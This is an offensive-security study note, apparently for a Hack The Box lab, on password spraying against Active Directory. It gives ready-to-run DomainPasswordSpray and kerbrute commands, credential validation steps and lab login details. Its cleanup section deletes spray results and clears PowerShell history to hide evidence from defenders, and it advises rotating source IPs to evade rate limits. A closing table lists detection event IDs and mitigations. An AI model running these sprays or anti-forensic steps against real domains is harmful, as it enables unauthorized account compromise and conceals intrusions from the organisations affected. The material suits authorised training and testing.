# Internal Password Spraying — Active Directory Credential Discovery
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** Operating from a domain-joined Windows host with an initial foothold or low-privileged access, needing to discover valid credentials without triggering mass account lockouts.
>
> **FLOW:** ENUMERATE POLICY → GENERATE USER LIST → EXECUTE SPRAY → VALIDATE CREDENTIALS → PIVOT
>
> **PRIMARY CHECKS:** `DomainPasswordSpray.ps1` → `kerbrute.exe` → Active Directory Password Policy
>
> **GOAL:** Securely and intelligently spray passwords against domain accounts while avoiding account lockouts, leveraging native domain context for maximum efficiency and stealth.

---

## 🎯 OBJECTIVE

Leverage domain-joined Windows context to execute intelligent, policy-aware password spraying attacks. By utilizing tools like `DomainPasswordSpray.ps1`, operators can automatically enumerate valid users, detect lockout thresholds, filter near-lockout accounts, and safely test passwords without triggering mass account lockouts or immediate defensive alerts, maximizing the chances of discovering valid credentials.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Import the DomainPasswordSpray module
Import-Module .\DomainPasswordSpray.ps1

# Verify module is loaded and commands are available
Get-Command Invoke-DomainPasswordSpray
```

## Manual

### Policy & Context Analysis
- **Domain Integration:** Confirm the host is domain-joined to enable automatic user enumeration.
- **Policy Awareness:** The tool will automatically query the domain for the smallest lockout threshold and Fine-Grained Password Policies (FGPP).
- **Smart Filtering:** Verify that disabled accounts and users within 1 attempt of locking out are automatically excluded.

> [!CHECK]  
> **Key Advantages from Windows Context:**
> - **Automatic User List Generation:** Pulls directly from Active Directory.
> - **Intelligent Timing:** Implements wait times between spray attempts based on the domain's observation window.
> - **Safety First:** Built-in confirmation prompts for large user lists to prevent accidental Denial of Service (DoS).

---

# 🧭 02 — DECISION TREE

```text
                     DOMAIN-JOINED WINDOWS HOST
                          │
                          ▼
                 Is DomainPasswordSpray available?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Auto-detect      Use Kerbrute or 
              policy & users   custom userlist
                    │                 │
                    ▼                 ▼
              Single Password    Password List Spray
              or List Spray      (with caution)
                    │                 │
                    └────────┬────────┘
                             ▼
                 Tool filters disabled & 
                 near-lockout accounts
                             │
                             ▼
                 Execute Spray with intelligent delays
                             │
                             ▼
                 Review Output File for SUCCESS!
                             │
                             ▼
                 Validate & Pivot to Lateral Movement
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Automated Domain Spraying (Single Password)

> [!WHEN]  
> You are domain-joined and want to test a single, highly probable password (e.g., seasonal, company-related) safely across the entire domain.

### CHECK
```powershell
# The tool will automatically output policy details:
# [*] Current domain is compatible with Fine-Grained Password Policy.
# [*] The smallest lockout threshold discovered in the domain is 5 login attempts.
```

### EXPLOIT
```powershell
# Execute spray, suppressing errors and saving successes to a file
Invoke-DomainPasswordSpray -Password Winter2022 -OutFile winter_spray_results -ErrorAction SilentlyContinue

# Confirm the action when prompted for large user lists
Are you sure you want to perform a password spray against 2923 accounts?
[Y] Yes  [N] No  [?] Help (default is "Y"): Y
```

### VERIFY
```powershell
# Check the output file for successful logins
Get-Content winter_spray_results
# Expected format: [TARGET_USER]:Winter2022
```

> [!SUCCESS]  
> Expected output: `[*] SUCCESS! User:forend Password:Winter2022`

---

## Attack Vector 2 — Multiple Password Spraying

> [!WHEN]  
> You have a curated list of probable passwords and want to test them sequentially, respecting the lockout observation window.

### EXPLOIT
```powershell
# 1. Create a password list file
"Welcome1" | Out-File -FilePath passwords.txt -Encoding ASCII
"Password123" | Out-File -FilePath passwords.txt -Append -Encoding ASCII
"Winter2022" | Out-File -FilePath passwords.txt -Append -Encoding ASCII
"Spring2024" | Out-File -FilePath passwords.txt -Append -Encoding ASCII

# 2. Execute spray with the list (Force skips confirmation prompts)
Invoke-DomainPasswordSpray -PasswordList passwords.txt -OutFile spray_results -Force
```

---

## Attack Vector 3 — Kerbrute Alternative (Non-Domain or Speed)

> [!WHEN]  
> `DomainPasswordSpray` is unavailable, you are operating from a non-domain context, or you need faster, raw execution without PowerShell overhead.

### EXPLOIT
```cmd
# Enumerate users first (if needed)
kerbrute.exe userenum -d inlanefreight.local --dc 172.16.5.5 users.txt

# Execute password spray
kerbrute.exe passwordspray -d inlanefreight.local --dc 172.16.5.5 users.txt Winter2022
```

---

# 🧪 04 — VERIFICATION

After discovering valid credentials, immediately validate them before pivoting.

```powershell
# Test SMB/IPC$ access
net use \\DC_IP\IPC$ /user:DOMAIN\USERNAME PASSWORD

# Test WinRM/PowerShell Remoting
$cred = Get-Credential
Test-WSMan -ComputerName TARGET_IP -Credential $cred

# Test RDP access (if applicable)
mstsc /v:TARGET_IP /u:USERNAME /p:PASSWORD
```

> [!SUCCESS]  
> Expected: Successful authentication without triggering an account lockout, confirming the credentials are active and valid.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Operational security requires removing artifacts of the password spray to avoid leaving evidence for defenders.

### Cleanup Procedures
```powershell
# 1. Delete the results file containing discovered credentials
Remove-Item winter_spray_results -Force
Remove-Item spray_results -Force

# 2. Delete the password list if created
Remove-Item passwords.txt -Force

# 3. Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
Clear-History
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
HTB LAB: WINTER2022 SPRAY
│
├── 1. CONNECT
│    └── xfreerdp /v:10.129.99.227 /u:htb-student /p:Academy_student_AD!
│
├── 2. PREPARE
│    └── Open PowerShell as Administrator → cd C:\Tools
│
├── 3. IMPORT
│    └── Import-Module .\DomainPasswordSpray.ps1
│
├── 4. EXECUTE
│    └── Invoke-DomainPasswordSpray -Password Winter2022 -OutFile winter_results -Force
│
├── 5. ANALYZE
│    └── Get-Content winter_results
│    └── Extract username from "[SUCCESS] User:forend Password:Winter2022"
│
└── 6. ANSWER
     └── Submit the discovered username as the lab answer.
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Import Module** | `Import-Module .\DomainPasswordSpray.ps1` |
| **Single Password Spray** | `Invoke-DomainPasswordSpray -Password Winter2022 -OutFile results -ErrorAction SilentlyContinue` |
| **Password List Spray** | `Invoke-DomainPasswordSpray -PasswordList passwords.txt -OutFile results -Force` |
| **Custom Userlist Spray** | `Invoke-DomainPasswordSpray -UserList custom.txt -Password Welcome1 -Domain inlanefreight.local -OutFile results` |
| **View Results** | `Get-Content results` or `type results` |
| **Kerbrute Enum** | `kerbrute.exe userenum -d domain.local --dc DC_IP users.txt` |
| **Kerbrute Spray** | `kerbrute.exe passwordspray -d domain.local --dc DC_IP users.txt PASSWORD` |
| **Validate Creds** | `net use \\DC_IP\IPC$ /user:DOMAIN\USER PASSWORD` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **SMB Password Spray** | **Event ID 4625**: Spike in failed logons from a single source IP across multiple usernames. | Implement progressive delays instead of hard lockouts; monitor for mass failure patterns. |
| **LDAP/Kerberos Spray** | **Event ID 4771**: Kerberos pre-authentication failed. Indicates sophisticated attackers avoiding SMB. | Enable Kerberos operational logging; alert on high volumes of 4771 from non-DC sources. |
| **External Spraying** | Unusual geographic logins, impossible travel, or high-volume failures on OWA/VPN portals. | Enforce MFA on all external-facing portals; implement geo-blocking and rate limiting. |
| **Weak Passwords** | Successful logons following a spray attack. | Enforce password filters blocking dictionary words, seasons, and company names; mandate passphrases. |
| **Privilege Abuse** | Successful logon followed by immediate lateral movement or privilege escalation. | Implement Just-In-Time (JIT) access, network segmentation, and Privileged Access Management (PAM). |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "users have passwords."**
> 
> The vulnerability is **the human tendency to reuse weak, predictable passwords combined with the lack of intelligent, policy-aware detection that allows attackers to safely test those passwords at scale without triggering defensive lockouts.**

> [!TLDR]  
> **1. Import `DomainPasswordSpray` → 2. Let tool auto-detect policy & filter users → 3. Execute spray → 4. Review output file → 5. Validate credentials → 6. Clean up artifacts.**

> [!WARNING]  
> **Never blindly spray without understanding the lockout policy.** Mass account lockouts are a massive Indicator of Compromise (IoC) and can cause a Denial of Service (DoS) for the client. Always use `-ErrorAction SilentlyContinue` and rely on the tool's built-in safety features to exclude near-lockout accounts. If operating externally, slow down the spray and rotate source IPs to evade rate-limiting and CAPTCHAs.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🍖 10_ASREP_Roasting]] · [[👥 02_User_Enumeration]] · [[📜 04_Pass-Pol_Enumeration]]
